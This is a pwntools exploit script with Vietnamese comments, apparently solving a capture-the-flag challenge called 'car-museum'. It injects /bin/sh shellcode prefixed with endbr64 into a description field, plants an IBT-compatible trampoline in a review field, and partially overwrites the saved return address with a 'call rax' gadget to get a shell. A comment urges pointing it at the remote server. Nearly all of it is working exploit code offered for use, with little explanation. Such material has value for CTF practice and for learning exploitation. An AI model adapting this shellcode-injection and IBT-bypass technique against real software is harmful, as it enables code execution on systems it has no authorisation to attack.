from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

exe = './car-museum'
elf = context.binary = ELF(exe)

# =========================================================
# LỜI KHUYÊN TỪ TẬN ĐÁY LÒNG: Hãy đánh thẳng vào Server!
# Bỏ comment dòng remote bên dưới và điền IP/Port vào
# =========================================================
p = process(exe)
# p = remote('IP_CUA_SERVER', PORT)

CALL_RAX_ADDR = 0x401014 

# =======================================================================
# STAGE 1: Bơm Shellcode (Trang bị thêm khiên IBT)
# =======================================================================
log.info("Stage 1: Tiêm Shellcode chính vào Description của Cat 0")

# Thêm lệnh endbr64 ở ngay đầu để CPU cho phép nhảy vào đây
payload_stage1 = asm('endbr64') + b'\x90' * 8 + asm(shellcraft.sh())

p.sendlineafter(b"Choice: ", b"3")
p.sendlineafter(b"Which cat's description are you editing? ", b"0")
p.sendlineafter(b"New description: ", payload_stage1)

# =======================================================================
# STAGE 2: Trampoline kháng IBT
# =======================================================================
log.info("Stage 2: Viết Review chứa Trampoline và ghi đè Return Address")

p.sendlineafter(b"Choice: ", b"4")
p.sendlineafter(b"Would you like to write a quick review? [y/n]: ", b"y")

# Trampoline cũng bắt buộc phải bắt đầu bằng endbr64 vì nó được gọi bằng call rax
# Khoảng cách về đúng đỉnh Description là chuẩn 0x314 bytes
trampoline_asm = '''
    endbr64
    xor rbx, rbx
    mov bx, 0x314
    sub rax, rbx
    jmp rax
'''
trampoline = asm(trampoline_asm) # Dài 16 bytes

# Căn lề padding (28 - 16 = 12 bytes)
padding_length = 28 - len(trampoline)
payload_stage2 = trampoline + (b"A" * padding_length)

# Ghi đè 3 bytes cuối của RIP
payload_stage2 += p64(CALL_RAX_ADDR)[:3] 

p.sendlineafter(b"Review: ", payload_stage2)

# =======================================================================
# 3. NHẬN SHELL
# =======================================================================
log.success("Đã gửi xong Payload! Bắt đầu tương tác với Shell...")
p.interactive()